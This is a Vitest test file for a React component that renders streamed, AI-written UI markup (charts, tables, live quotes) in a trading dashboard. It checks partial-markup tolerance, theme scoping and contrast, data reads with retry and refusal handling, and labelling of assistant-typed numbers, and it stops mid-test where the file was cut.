/**
 * What the OpenUI block has to survive.
 *
 * The string it is given is **incomplete for most of a turn**: the model writes
 * it a piece at a time and the component is re-rendered after every flush. So
 * the tests here are about the half-written cases rather than the finished one,
 * plus the isolation and the theme that protect the rest of the product.
 *
 * - A statement cut mid-string must render what has resolved and hold the rest,
 *   with no throw and no error text where an answer should be.
 * - The whole accumulated string goes in every time. Feeding the delta renders
 *   one fragment and loses everything before it.
 * - The Intelligent UI library's variables are written to the view's own scope,
 *   in OpenAlgo's light or dark mode, never to `body`.
 */

import { readFileSync } from 'node:fs'
import path from 'node:path'
import {
  ThemeProvider as DashboardThemeProvider,
  library as dashboardLibrary,
} from '@openuidev/dashboard-library'
import { Renderer } from '@openuidev/react-lang'
import { QueryClient, QueryClientProvider } from '@tanstack/react-query'
import { act, render, screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import type { ReactNode } from 'react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { DASHBOARD_THEME } from '@/lib/agent/dashboardTheme'
import { SourceBook } from '@/lib/agent/viewData'
import { ViewHostContext, ViewScopeContext } from '@/lib/agent/viewScope'
import { viewTokens } from '@/lib/agent/viewTokens'
import { OPEN_WEB_PAGE } from '@/lib/agent/webSources'
import { useThemeStore } from '@/stores/themeStore'
import { contrast } from '@/test/contrast'
import { feed } from '@/test/marketDataHarness'
import { BUDGET } from './live'
import { OpenUiBoundary, OpenUiViz } from './OpenUiViz'
import { agentViewLibrary, candleArgs, readAgentView, ViewSources } from './viewComponents'

/**
 * The Intelligent UI library's six chart colours (intelligentChart1 to 6), the
 * same in light and dark. @openuidev/intelligent-ui-library 0.0.6 does not
 * export its themes, so they are written out here.
 */
const INTELLIGENT_CHART = ['#0285ff', '#00a67d', '#8b5cf6', '#f4a340', '#e46d91', '#4b9ca6']

const client = vi.hoisted(() => ({ post: vi.fn(), put: vi.fn() }))
const composer = vi.hoisted(() => ({ prefillComposer: vi.fn(() => true) }))

vi.mock('@/api/client', () => ({ webClient: client }))
vi.mock('@/lib/MarketDataManager', () => import('@/test/marketDataHarness'))
vi.mock('@/lib/agent/composer', async (importOriginal) => ({
  ...(await importOriginal<typeof import('@/lib/agent/composer')>()),
  prefillComposer: composer.prefillComposer,
}))

// jsdom has no canvas; react-components' charts measure their tick labels with one.
beforeEach(() => {
  vi.spyOn(HTMLCanvasElement.prototype, 'getContext').mockImplementation((() => ({
    font: '',
    measureText: (text: string) => ({ width: text.length * 6 }),
  })) as never)
  useThemeStore.setState({ mode: 'light', appMode: 'live' })
})

afterEach(() => {
  vi.restoreAllMocks()
})

const FINISHED = [
  'root = Col([title, note])',
  'title = Title("Position sizes", "lg")',
  'note = Text("Three open positions.")',
].join('\n')

// ---------------------------------------------------------------------------
// The theme, read back from the styles the providers wrote
// ---------------------------------------------------------------------------

interface ViewTheme {
  mode: string
  /** The scope's rules, as the library's ThemeProvider wrote them. */
  rules: string
  /** Every custom property set on the scope. */
  vars: Record<string, string>
}

function themeOf(container: HTMLElement): ViewTheme {
  const scope = container.querySelector('[data-openui-intelligent-mode]')
  if (!scope) throw new Error('no Intelligent UI scope')
  const name = [...scope.classList].find((item) => item.startsWith('openui-intelligent-theme-'))
  const styles = [...document.head.querySelectorAll('style')]
    .map((node) => node.textContent ?? '')
    .filter((text) => text.split('{')[0].includes(`.${name}`))
  const vars: Record<string, string> = {}
  for (const text of styles) {
    for (const match of text.matchAll(/(--[\w-]+):\s*([^;}]+)/g)) vars[match[1]] = match[2].trim()
  }
  return {
    mode: scope.getAttribute('data-openui-intelligent-mode') ?? '',
    rules: styles.find((text) => text.includes('color-scheme')) ?? '',
    vars,
  }
}

/** A CSS value with every `var()` replaced by what the scope sets, or its fallback. */
function resolve(value: string, vars: Record<string, string>): string {
  const text = value.trim()
  if (!text.startsWith('var(')) return text
  let depth = 0
  let comma = -1
  let end = -1
  for (let index = 4; index < text.length; index += 1) {
    const char = text[index]
    if (char === '(') depth += 1
    else if (char === ')') {
      if (depth === 0) {
        end = index
        break
      }
      depth -= 1
    } else if (char === ',' && depth === 0 && comma < 0) comma = index
  }
  const name = text.slice(4, comma < 0 ? end : comma).trim()
  if (vars[name] !== undefined) return resolve(vars[name], vars)
  return comma < 0 ? '' : resolve(text.slice(comma + 1, end), vars)
}

/** The `fill` react-components gives a chart's value tick labels, once one is drawn. */
function tickFill(container: HTMLElement): string {
  if (!container.querySelector('[class*="-chart-y-tick"]')) throw new Error('no chart tick')
  const rules = [...document.head.querySelectorAll('style')].map((node) => node.textContent ?? '')
  const fill = /fill:\s*(var\(--openui-text-neutral-secondary[^;]*\));/.exec(rules.join('\n'))?.[1]
  if (!fill) throw new Error('no tick fill')
  return fill
}

/** OpenAlgo's theme variables as `src/index.css` sets them for a selector, the last one winning. */
function appTheme(selector: string): Record<string, string> {
  const css = readFileSync(path.join(process.cwd(), 'src', 'index.css'), 'utf-8')
  const blocks = [...css.matchAll(/^(:root|\.dark|\.analyzer) \{([^}]*)\}/gm)]
  const vars: Record<string, string> = {}
  for (const [, name, body] of blocks) {
    if (name !== selector) continue
    for (const match of body.matchAll(/(--[\w-]+):\s*([^;]+);/g)) vars[match[1]] = match[2].trim()
  }
  return vars
}

const APP = {
  light: appTheme(':root'),
  dark: { ...appTheme(':root'), ...appTheme('.dark') },
  analyzer: { ...appTheme(':root'), ...appTheme('.analyzer') },
}

/** OpenAlgo's page background in each theme (`src/index.css`). */
const PAGE = {
  light: 'oklch(1 0 0)',
  dark: 'oklch(0.145 0 0)',
  analyzer: 'oklch(0.16 0.02 280)',
}

const CARD_WITH_CHART = [
  'root = Col([Card([Title("Holdings", "md"), Caption("Value by symbol"), Text("Three holdings."), c])])',
  'c = Chart("line", [{t: "a", v: 1}, {t: "b", v: 2}], "t", ["v"])',
].join('\n')

describe('OpenUiViz', () => {
  it('renders nothing at all before the first token', () => {
    const { container } = render(<OpenUiViz markup="" />)
    expect(container).toBeEmptyDOMElement()
    const { container: blank } = render(<OpenUiViz markup={'   \n  '} />)
    expect(blank).toBeEmptyDOMElement()
  })

  it('renders a finished block with the Intelligent UI library', () => {
    const { container } = render(<OpenUiViz markup={FINISHED} />)
    expect(screen.getByText('Position sizes')).toHaveClass('openui-intelligent-title')
    expect(screen.getByText('Three open positions.')).toHaveClass('openui-intelligent-text')
    expect(container.querySelector('.openui-intelligent-col')).not.toBeNull()
  })

  it('survives markup cut at every character', () => {
    for (let length = 1; length <= FINISHED.length; length += 1) {
      const partial = FINISHED.slice(0, length)
      expect(() => render(<OpenUiViz markup={partial} streaming />).unmount()).not.toThrow()
    }
  })

  it('takes the whole accumulated string on each render, not the delta', () => {
    const { rerender } = render(<OpenUiViz markup="root = Col([title])" streaming />)
    rerender(<OpenUiViz markup={`root = Col([title])\ntitle = Title("Posi`} streaming />)
    rerender(<OpenUiViz markup={FINISHED} streaming={false} />)

    expect(screen.getByText('Position sizes')).toBeInTheDocument()
    expect(screen.getByText('Three open positions.')).toBeInTheDocument()
  })

  it('keeps its theme variables out of the rest of the app', () => {
    const { container } = render(<OpenUiViz markup={FINISHED} />)
    const scoped = [
      ...document.head.querySelectorAll(
        'style[data-openui-theme], style[data-openui-intelligent-theme]'
      ),
    ]
    expect(scoped.length).toBeGreaterThan(0)
    for (const node of scoped) {
      const selectors = (node.textContent ?? '').split('{')[0].split(',')
      for (const selector of selectors) {
        expect(selector.trim()).toMatch(/^\.openui-(intelligent-theme|theme-portal)-/)
      }
    }
    expect(themeOf(container).vars['--openui-text-neutral-primary']).toBe('var(--foreground)')
    expect(themeOf(container).vars['--openui-intelligent-canvas']).toBe('var(--card)')
  })
})

describe('the theme of a view', () => {
  it('sits on OpenAlgo card and text in the dark theme, readable on its background', () => {
    useThemeStore.setState({ mode: 'dark', appMode: 'live' })
    const { container } = render(<OpenUiViz markup={CARD_WITH_CHART} />)
    const theme = themeOf(container)
    const vars = { ...APP.dark, ...theme.vars }

    expect(theme.mode).toBe('dark')
    expect(theme.rules).toContain('color-scheme: dark')
    expect(theme.rules).toContain('color: var(--openui-text-neutral-primary)')
    const body = resolve('var(--openui-text-neutral-primary)', vars)
    const muted = resolve(viewTokens.muted, vars)
    const axis = resolve(tickFill(container), vars)
    const card = resolve(viewTokens.canvas, vars)
    expect(body).toBe(APP.dark['--foreground'])
    expect(muted).toBe(APP.dark['--muted-foreground'])
    expect(axis).toBe(APP.dark['--muted-foreground'])
    expect(card).toBe(APP.dark['--card'])

    for (const ground of [PAGE.dark, card]) {
      expect(contrast(body, ground)).toBeGreaterThanOrEqual(4.5)
      expect(contrast(muted, ground)).toBeGreaterThanOrEqual(4.5)
      expect(contrast(axis, ground)).toBeGreaterThanOrEqual(4.5)
    }
  })

  it('draws a light view readable on the light page', () => {
    const { container } = render(<OpenUiViz markup={CARD_WITH_CHART} />)
    const theme = themeOf(container)
    const vars = { ...APP.light, ...theme.vars }

    expect(theme.mode).toBe('light')
    const body = resolve('var(--openui-text-neutral-primary)', vars)
    const axis = resolve(tickFill(container), vars)
    const card = resolve(viewTokens.canvas, vars)
    expect(body).toBe(APP.light['--foreground'])
    expect(card).toBe(APP.light['--card'])
    for (const ground of [PAGE.light, card]) {
      expect(contrast(body, ground)).toBeGreaterThanOrEqual(4.5)
      expect(contrast(axis, ground)).toBeGreaterThanOrEqual(4.5)
    }
  })

  it('switches live when the trader toggles the theme, and sits on the Analyzer card', () => {
    const { container } = render(<OpenUiViz markup={CARD_WITH_CHART} />)
    expect(themeOf(container).mode).toBe('light')

    act(() => useThemeStore.setState({ mode: 'dark' }))
    const dark = themeOf(container)
    expect(dark.mode).toBe('dark')
    expect(resolve('var(--openui-text-neutral-primary)', { ...APP.dark, ...dark.vars })).toBe(
      APP.dark['--foreground']
    )

    act(() => useThemeStore.setState({ mode: 'light', appMode: 'analyzer' }))
    const analyzer = themeOf(container)
    const vars = { ...APP.analyzer, ...analyzer.vars }
    expect(analyzer.mode).toBe('dark')
    const body = resolve('var(--openui-text-neutral-primary)', vars)
    const card = resolve(viewTokens.canvas, vars)
    expect(card).toBe(APP.analyzer['--card'])
    expect(contrast(body, PAGE.analyzer)).toBeGreaterThanOrEqual(4.5)
    expect(contrast(body, card)).toBeGreaterThanOrEqual(4.5)

    act(() => useThemeStore.setState({ mode: 'dark', appMode: 'analyzer' }))
    expect(themeOf(container).mode).toBe('dark')

    act(() => useThemeStore.setState({ mode: 'light', appMode: 'live' }))
    expect(themeOf(container).mode).toBe('light')
  })
})

describe("a view's Chart is the Intelligent UI library's own", () => {
  const QUARTERS =
    '[{quarter: "Q1", revenue: 41200000, profit: 96}, {quarter: "Q2", revenue: 45500000, profit: 104}]'

  it.each([
    [
      'donut',
      'Chart("donut", [{h: "Promoters", s: 50.3}, {h: "FIIs", s: 22.1}], "h", ["s"], "percent")',
      'openui-pie-chart',
    ],
    ['line', `Chart("line", ${QUARTERS}, "quarter", ["profit"])`, 'openui-line-chart'],
    ['bar', `Chart("bar", ${QUARTERS}, "quarter", ["revenue", "profit"])`, 'openui-bar-chart'],
  ])('draws a %s with react-components', (_type, chart, root) => {
    const { container } = render(<OpenUiViz markup={`root = Col([c])\nc = ${chart}`} />)
    expect(container.querySelector(`.${root}`)).not.toBeNull()
    expect(container.querySelector('.openui-default-legend, .openui-stacked-legend')).not.toBeNull()
  })

  it('hides a series when its legend item is clicked', async () => {
    const user = userEvent.setup()
    const { container } = render(
      <OpenUiViz
        markup={`root = Col([c])\nc = Chart("bar", ${QUARTERS}, "quarter", ["revenue", "profit"])`}
      />
    )
    const profit = () => container.querySelectorAll(`path[fill="${INTELLIGENT_CHART[1]}"]`)
    expect(profit()).toHaveLength(2)

    await user.click(screen.getByText('Profit'))

    expect(profit()).toHaveLength(0)
    expect(container.querySelectorAll(`path[fill="${INTELLIGENT_CHART[0]}"]`)).toHaveLength(2)
  })

  it('writes value ticks in lakh and crore, never K or M', () => {
    const { container } = render(
      <OpenUiViz
        markup={`root = Col([c])\nc = Chart("bar", ${QUARTERS}, "quarter", ["revenue"])`}
      />
    )
    const ticks = [...container.querySelectorAll('.openui-bar-chart-y-tick')].map(
      (tick) => tick.textContent ?? ''
    )
    expect(ticks.length).toBeGreaterThan(1)
    expect(ticks.some((tick) => tick.endsWith('Cr'))).toBe(true)
    for (const tick of ticks) expect(tick).not.toMatch(/[KMBT]$/)
  })

  it.each([
    [
      'epoch seconds',
      '[{time: 1765424700, close: 1}, {time: 1765428300, close: 2}]',
      'time',
      ['09:15', '10:15'],
    ],
    [
      'epoch milliseconds',
      '[{ts: 1765424700000, close: 1}, {ts: 1765511100000, close: 2}]',
      'ts',
      ['11 Dec', '12 Dec'],
    ],
    [
      'ISO dates',
      '[{date: "2026-12-07", close: 1}, {date: "2026-12-08", close: 2}]',
      'date',
      ['07 Dec', '08 Dec'],
    ],
  ])('names x moments given as %s on the Indian clock', (_kind, rows, x, labels) => {
    const { container } = render(
      <OpenUiViz markup={`root = Col([c])\nc = Chart("line", ${rows}, "${x}", ["close"])`} />
    )
    const ticks = [...container.querySelectorAll('.openui-line-chart-x-tick')].map(
      (tick) => tick.textContent ?? ''
    )
    expect(ticks).toEqual(labels)
  })

  it('names a series by its label, or by its field in words', () => {
    render(
      <OpenUiViz
        markup={
          'root = Col([c])\nc = Chart("bar", [{s: "NIFTY", call_oi: 4, pe_oi: 3}], "s", ["call_oi", "pe_oi"], null, null, null, ["Calls"])'
        }
      />
    )
    expect(screen.getByText('Calls')).toBeInTheDocument()
    expect(screen.getByText('PE OI')).toBeInTheDocument()
  })

  it('breaks a line and draws no point where a figure is missing', () => {
    const rows =
      '[{strike: "24000", oi: 1200}, {strike: "24100", oi: 1300}, {strike: "24200", oi: null}, {strike: "24300", oi: 900}, {strike: "24400", oi: 950}]'
    const line = render(
      <OpenUiViz markup={`root = Col([c])\nc = Chart("line", ${rows}, "strike", ["oi"])`} />
    )
    const drawn = line.container.querySelector('.openui-line-chart-line')?.getAttribute('d') ?? ''
    expect(drawn.match(/M/g)).toHaveLength(2)
    line.unmount()

    const points = render(
      <OpenUiViz
        markup={`root = Col([c])\nc = Chart("scatter", [{iv: 14, oi: 1200}, {iv: null, oi: 900}, {iv: 16, oi: null}], "iv", ["oi"])`}
      />
    )
    expect(points.container.querySelectorAll('.openui-scatter-chart-dot')).toHaveLength(1)
  })

  it("draws series in the Intelligent UI library's six chart colours, in order", () => {
    const rows = '[{k: "a", s1: 1, s2: 2, s3: 3, s4: 4, s5: 5, s6: 6}]'
    const { container } = render(
      <OpenUiViz
        markup={`root = Col([c])\nc = Chart("bar", ${rows}, "k", ["s1", "s2", "s3", "s4", "s5", "s6"])`}
      />
    )
    const fills = [...container.querySelectorAll('.openui-bar-chart-bar')].map((bar) =>
      bar.getAttribute('fill')
    )
    expect(fills).toEqual([...INTELLIGENT_CHART])
  })

  it.each([
    ['light', 'light', 'live'],
    ['dark', 'dark', 'live'],
    ['analyzer', 'light', 'analyzer'],
  ] as const)('sits a view and a data view on the same card in %s', (theme, mode, appMode) => {
    useThemeStore.setState({ mode, appMode })
    const { container } = render(<OpenUiViz markup={CARD_WITH_CHART} />)
    const vars = { ...APP[theme], ...themeOf(container).vars }
    const card = DASHBOARD_THEME.surface ?? ''

    expect(resolve(viewTokens.canvas, vars)).toBe(APP[theme]['--card'])
    expect(resolve(card, vars)).toBe(APP[theme]['--card'])
  })
})

// ---------------------------------------------------------------------------
// Views on real data
// ---------------------------------------------------------------------------

const CHAT = 41
const VIEW = '0123456789ab'

/** The arguments of every read a view posted, by tool. */
function reads(tool: string): unknown[] {
  return client.post.mock.calls
    .filter(([, body]) => (body as { tool: string }).tool === tool)
    .map(([, body]) => (body as { args: unknown }).args)
}

function answer(by: Record<string, (args: Record<string, unknown>) => unknown>) {
  client.post.mockImplementation(
    async (_url: string, body?: { tool: string; args: Record<string, unknown> }) => {
      if (!body) return { data: {} }
      const reply = by[body.tool]
      if (!reply) throw new Error(`no answer for ${body.tool}`)
      const data = reply(body.args)
      if (data instanceof Error) throw data
      return {
        data: { status: 'success', data, source: `${body.tool} read`, as_of: 1, cached: false },
      }
    }
  )
}

function view(
  markup: string,
  extra: {
    state?: Record<string, unknown>
    streaming?: boolean
    pages?: readonly string[]
  } = {}
) {
  const queries = new QueryClient({ defaultOptions: { queries: { retry: false } } })
  const wrapper = ({ children }: { children: ReactNode }) => (
    <QueryClientProvider client={queries}>
      <ViewHostContext.Provider value={{ conversationId: CHAT }}>
        {children}
      </ViewHostContext.Provider>
    </QueryClientProvider>
  )
  return render(<OpenUiViz markup={markup} view={VIEW} {...extra} />, { wrapper })
}

const HOUR = 3_600_000

/** A live quotes card as `stream_quotes` builds it, for one NSE instrument. */
function liveQuotesCard() {
  return {
    kind: 'live_quotes',
    title: 'Live quote',
    source: 'Live SBIN NSE (market data feed)',
    spec: {
      mode: 'LTP',
      currency: 'INR',
      account_mode: 'live',
      as_of: '2026-12-11T12:44:12+05:30',
      timezone: 'Asia/Kolkata',
      instruments: [
        {
          symbol: 'SBIN',
          exchange: 'NSE',
          calendar_exchange: 'NSE',
          is_index: false,
          is_derivative: false,
          seed: { ltp: 800, prev_close: 790 },
          change: 10,
          change_percent: 1.27,
        },
      ],
      subscribe: [{ symbol: 'SBIN', exchange: 'NSE' }],
      market: {
        date: '2026-12-11',
        as_of: '2026-12-11T12:44:12+05:30',
        timezone: 'Asia/Kolkata',
        known: true,
        exchanges: [
          {
            exchange: 'NSE',
            known: true,
            is_open: true,
            opens_at: Date.now() - HOUR,
            closes_at: Date.now() + HOUR,
          },
        ],
        is_open: true,
      },
    },
  }
}

describe('a view on real data', () => {
  beforeEach(() => {
    client.post.mockReset()
    client.put.mockReset()
    composer.prefillComposer.mockClear()
    feed.reset()
    BUDGET.reset()
  })

  afterEach(() => {
    vi.useRealTimers()
  })

  it('reads a Query through the view route and names where its figures came from', async () => {
    answer({
      positions: () => ({
        positions: [
          { symbol: 'SBIN', pnl: 120.5 },
          { symbol: 'INFY', pnl: -40 },
        ],
      }),
    })

    view(
      [
        'root = Col([Card([t])])',
        'pos = Query("positions", {}, {})',
        't = Table(["Symbol", "P&L"], @Each(pos.positions, "p", [p.symbol, p.pnl]))',
      ].join('\n')
    )

    expect(await screen.findByText('SBIN')).toBeInTheDocument()
    expect(screen.getByText('120.50')).toBeInTheDocument()
    expect(screen.getByText('Sources: positions read')).toBeInTheDocument()
    expect(reads('positions')).toEqual([{}])
  })

  it('keeps a view whose read failed on screen and says why, with no figure in its place', async () => {
    client.post.mockRejectedValue(
      Object.assign(new Error('refused'), {
        isAxiosError: true,
        response: {
          status: 403,
          data: { message: 'Notes only has its account tools off.', state: 'off' },
        },
      })
    )

    const { container } = view(
      [
        'root = Col([Title("Funds", "md"), cash])',
        'f = Query("funds", {}, {})',
        'cash = Title(@Format(f.availablecash, "number", 2), "2xl")',
      ].join('\n')
    )

    expect(await screen.findByText(/Notes only has its account tools off\./)).toBeInTheDocument()
    expect(screen.getByText('Funds')).toBeInTheDocument()
    expect(container.textContent).not.toMatch(/\d/)
  })

  it('dims under the spinner while a picker reads something new, not while a live field ticks', async () => {
    let release = () => {}
    client.post.mockImplementation(
      async (_url: string, body: { tool: string; args: Record<string, unknown> }) => {
        if (body.args.interval === '5m')
          await new Promise<void>((done) => {
            release = done
          })
        return {
          data: {
            status: 'success',
            data: { candles: [{ timestamp: `t-${body.args.interval}`, close: 1 }] },
            source: 'history read',
            as_of: 1,
            cached: false,
          },
        }
      }
    )
    const user = userEvent.setup()
    const { container } = view(
      [
        'root = Col([tfs, t, s])',
        '$tf = "15m"',
        'tfs = SegmentedControl($tf, [{value: "5m", label: "5 min"}, {value: "15m", label: "15 min"}])',
        'h = Query("history", {symbol: "INFY", exchange: "NSE", interval: $tf}, {})',
        'q = Query("live_ltp", {symbol: "SBIN", exchange: "NSE"}, {}, 1)',
        't = Table(["Time"], @Each(h.candles, "c", [c.timestamp]))',
        's = Title(@Format(q.ltp, "number", 2), "2xl")',
      ].join('\n')
    )
    const content = () => container.querySelector<HTMLElement>('[aria-busy]')
    expect(await screen.findByText('t-15m')).toBeInTheDocument()
    await waitFor(() => expect(feed.live()).toEqual(['NSE:SBIN:LTP']))
    await waitFor(() => expect(content()?.style.opacity).toBe('1'))

    const seen: string[] = []
    const watcher = new MutationObserver(() => seen.push(content()?.style.opacity ?? ''))
    const node = content()
    if (node) watcher.observe(node, { attributes: true, attributeFilter: ['style'] })
    for (const ltp of [801, 802, 803]) {
      act(() => feed.push('SBIN', 'NSE', { ltp }))
      await new Promise((done) => setTimeout(done, 1100))
    }
    expect(await screen.findByText('803.00')).toBeInTheDocument()
    expect(seen).not.toContain('0.7')
    watcher.disconnect()

    await user.click(screen.getByRole('radio', { name: '5 min' }))
    await waitFor(() => expect(content()?.style.opacity).toBe('0.7'))
    expect(screen.getByRole('status', { name: 'Loading data' })).toBeInTheDocument()

    act(() => release())
    expect(await screen.findByText('t-5m')).toBeInTheDocument()
    await waitFor(() => expect(content()?.style.opacity).toBe('1'))
    expect(screen.queryByRole('status', { name: 'Loading data' })).toBeNull()
  }, 15_000)

  it('offers Retry beside the Sources line when a read failed, and reads it again', async () => {
    let fail = true
    client.post.mockImplementation(async () => {
      if (fail) {
        throw Object.assign(new Error('down'), {
          isAxiosError: true,
          response: {
            status: 502,
            data: { message: 'OpenAlgo could not reach the broker.', state: 'failed' },
          },
        })
      }
      return {
        data: {
          status: 'success',
          data: { availablecash: 1234.5 },
          source: 'Funds',
          as_of: 1,
          cached: false,
        },
      }
    })
    const user = userEvent.setup()
    view(
      [
        'root = Col([cash])',
        'f = Query("funds", {}, {})',
        'cash = Title(@Format(f.availablecash, "number", 2), "2xl")',
      ].join('\n')
    )
    expect(await screen.findByText(/could not reach the broker/)).toBeInTheDocument()

    fail = false
    await user.click(screen.getByRole('button', { name: 'Retry' }))

    expect(await screen.findByText('1,234.50')).toBeInTheDocument()
    expect(reads('funds')).toHaveLength(2)
    await waitFor(() => expect(screen.queryByRole('button', { name: 'Retry' })).toBeNull())
  })

  it('offers no Retry for a read that was refused, since reading again cannot help', async () => {
    client.post.mockImplementation(async () => {
      throw Object.assign(new Error('refused'), {
        isAxiosError: true,
        response: {
          status: 403,
          data: { message: 'This bot may not read funds.', state: 'refused' },
        },
      })
    })
    view(
      [
        'root = Col([cash])',
        'f = Query("funds", {}, {})',
        'cash = Title(@Format(f.availablecash, "number", 2), "2xl")',
      ].join('\n')
    )

    expect(await screen.findByText(/may not read funds/)).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: 'Retry' })).toBeNull()
  })

  it('leaves the implied volatility of a settled leg empty, and still shows its delta', async () => {
    answer({
      option_greeks: () => ({
        greeks: { delta: 1, gamma: 0, theta: 0, vega: 0 },
        implied_volatility: null,
      }),
    })

    view(
      [
        'root = Col([Title("Greeks", "md"), t])',
        'g = Query("option_greeks", {symbol: "RELIANCE29DEC261300CE", exchange: "NFO"}, {})',
        't = Table(["Greek", "Value"], [["IV", @Format(g.implied_volatility, "percent")], ["Raw IV", g.implied_volatility], ["Delta", @Format(g.greeks.delta, "number", 2)]])',
      ].join('\n')
    )

    expect((await screen.findByText('1.00')).closest('tr')?.textContent).toBe('Delta1.00')
    expect(screen.getByText('IV').closest('tr')?.textContent).toBe('IV')
    expect(screen.getByText('Raw IV').closest('tr')?.textContent).toBe('Raw IV')
  })

  it('says the numbers were typed when the markup holds them, and not for a label', async () => {
    const typed = view('root = Col([c])\nc = Chart("bar", [{k: "A", v: 24500}], "k", ["v"])')
    expect(await screen.findByText('Numbers typed by the assistant')).toBeInTheDocument()
    typed.unmount()

    const figure = view('root = Col([Title("Target 24,500.00", "md")])')
    expect(await screen.findByText('Numbers typed by the assistant')).toBeInTheDocument()
    figure.unmount()

    const strike = view('root = Col([Title("NIFTY 24000 CE", "md")])')
    expect(await screen.findByText('Numbers typed by the assistant')).toBeInTheDocument()
    strike.unmount()

    const dated = view(
      'root = Col([Title("Holdings", "md"), Text("Day 1 of 5, as of 11 Dec 2026 at 09:15")])'
    )
    expect(await screen.findByText('Holdings')).toBeInTheDocument()
    expect(screen.queryByText('Numbers typed by the assistant')).toBeNull()
    dated.unmount()

    const contract = view(
      'root = Col([Title("The call", "md"), c])\nc = Candlestick("NIFTY30DEC2624000CE", "NFO", "5m")'
    )
    expect(await screen.findByText('The call')).toBeInTheDocument()
    expect(screen.queryByText('Numbers typed by the assistant')).toBeNull()
    contract.unmount()

    answer({ history: () => ({ candles: [{ close: 1 }, { close: 2 }], reference_close: 1.5 }) })
    view(
      [
        'root = Col([Title("Banks today", "lg"), t])',
        'h0 = Query("history", {symbol: "HDFCBANK", exchange: "NSE", interval: "5m", sessions: 1}, {})',
        't = Table(["Symbol", "Today"], [["HDFCBANK", Sparkline(h0.candles.close, h0.reference_close)]])',
      ].join('\n')
    )
    expect(await screen.findByText(/^Sources:/)).toBeInTheDocument()
    expect(screen.queryByText(/Numbers typed by the assistant/)).toBeNull()
  })

  it.each([
    ['a Table row of strings', 't = Table(["LTP", "Change"], [["24,512.30", "+1.2%"]])'],
    ['a plain integer in text', 't = Text("NIFTY at 24350")'],
    ['a list item title', 't = List([ListItem("NIFTY 24,350", "up today")])'],
    ['a list item description', 't = List([ListItem("NIFTY", "closed at 24350.5")])'],
    ['text beside a read', 't = Text(["LTP ", q.quote.ltp, " target 24500"])'],
  ])('labels %s as typed, though a read sits beside it', async (_name, line) => {
    answer({ quotes: () => ({ quote: { ltp: 1 } }) })
    view(
      [
        'root = Col([Title("NIFTY now", "lg"), t])',
        'q = Query("quotes", {symbol: "NIFTY", exchange: "NSE_INDEX"}, {})',
        line,
      ].join('\n')
    )
    expect(await screen.findByText(/Numbers typed by the assistant/)).toBeInTheDocument()
  })

  it.each([
    ['a $variable in a Title', 'root = Col([t])\n$p = 24500\nt = Title("LTP " + $p, "2xl")'],
    [
      'a $variable that reads another',
      'root = Col([t])\n$a = 24500\n$b = $a\nt = Table(["LTP"], [[$b]])',
    ],
    [
      'a $variable in a Chart',
      'root = Col([c])\n$d = [{k: "A", v: 24500}]\nc = Chart("bar", $d, "k", ["v"])',
    ],
    ['short text', 'root = Col([t])\nt = Text("LTP 24k")'],
    [
      'a $variable in a dashboard Kpi',
      'root = Dashboard([s])\n$p = 24500\ns = Section("", [Kpis([Kpi("LTP", $p)])])',
    ],
    [
      'short text in a dashboard Kpi',
      'root = Dashboard([s])\ns = Section("", [Kpis([Kpi("LTP", "24k")])])',
    ],
  ])('labels %s as typed, and still draws it', async (_name, markup) => {
    const { container } = view(markup)

    expect(await screen.findByText('Numbers typed by the assistant')).toBeInTheDocument()
    expect(container.querySelector('[data-view]')).not.toHaveTextContent('could not be drawn')
  })

  it('does not call a figure typed for the $variable its read was asked with', async () => {
    answer({ history: () => ({ candles: [{ close: 1 }, { close: 2 }] }) })
    view(
      [
        'root = Col([p, t])',
        '$n = 250',
        'p = Select($n, ["100", "250"])',
        'h = Query("history", {symbol: "INFY", exchange: "NSE", interval: "D", bars: $n}, {candles: []})',
        't = Table(["Close"], @Each(h.candles, "r", [r.close]))',
      ]
        .join('\n')
        .replace('$n = 250', '$n = "10"')
    )

    expect(await screen.findByText(/^Sources:/)).toBeInTheDocument()
    expect(screen.queryByText(/Numbers typed by the assistant/)).toBeNull()
  })

  it('names on the Sources line only the reads a drawn prop shows', async () => {
    answer({ quotes: () => ({ quote: { ltp: 1 } }), funds: () => ({ availablecash: 5 }) })
    view(
      [
        'root = Col([t])',
        'q = Query("quotes", {symbol: "NIFTY", exchange: "NSE_INDEX"}, {})',
        'f = Query("funds", {}, {})',
        't = Text(["LTP ", q.quote.ltp])',
      ].join('\n')
    )
    const line = await screen.findByText(/^Sources:/)
    await waitFor(() => expect(reads('funds').length + reads('quotes').length).toBeGreaterThan(0))
    expect(line.textContent).not.toMatch(/Funds/i)
  })

  it('reruns its Query when a picker changes, with no new answer', async () => {
    answer({ history: (args) => ({ candles: [{ timestamp: `t-${args.interval}`, close: 1 }] }) })
    const user = userEvent.setup()

    view(
      [
        'root = Col([tfs, t])',
        '$tf = "15m"',
        'tfs = SegmentedControl($tf, [{value: "5m", label: "5 min"}, {value: "15m", label: "15 min"}])',
        'h = Query("history", {symbol: "INFY", exchange: "NSE", interval: $tf}, {})',
        't = Table(["Time"], @Each(h.candles, "c", [c.timestamp]))',
      ].join('\n')
    )
    expect(await screen.findByText('t-15m')).toBeInTheDocument()

    await user.click(screen.getByRole('radio', { name: '5 min' }))

    expect(await screen.findByText('t-5m')).toBeInTheDocument()
    expect(reads('history')).toEqual([
      { symbol: 'INFY', exchange: 'NSE', interval: '15m' },
      { symbol: 'INFY', exchange: 'NSE', interval: '5m' },
    ])
  })

  it('draws a line chart over a Query and reruns it from a Select', async () => {
    answer({
      history: (args) => ({
        candles: [
          { timestamp: 'a', close: 1 },
          { timestamp: String(args.interval), close: 2 },
        ],
      }),
    })
    const user = userEvent.setup()

    const { container } = view(
      [
        'root = Col([title, range, chart])',
        '$interval = "D"',
        'title = Title("NIFTY closes", "lg")',
        'range = Select($interval, [{value: "15m", label: "15 min"}, {value: "1h", label: "1 hour"}, {value: "D", label: "Daily"}], "Candle size")',
        'h = Query("history", {symbol: "NIFTY", exchange: "NSE_INDEX", interval: $interval}, {})',
        'chart = Chart("line", h.candles, "timestamp", ["close"])',
      ].join('\n')
    )
    await waitFor(() => expect(container.querySelector('.openui-line-chart')).not.toBeNull())
    expect(reads('history')).toHaveLength(1)

    await user.click(screen.getByRole('combobox'))
    await user.click(await screen.findByRole('option', { name: '1 hour' }))

    await waitFor(() =>
      expect(reads('history')).toEqual([
        { symbol: 'NIFTY', exchange: 'NSE_INDEX', interval: 'D' },
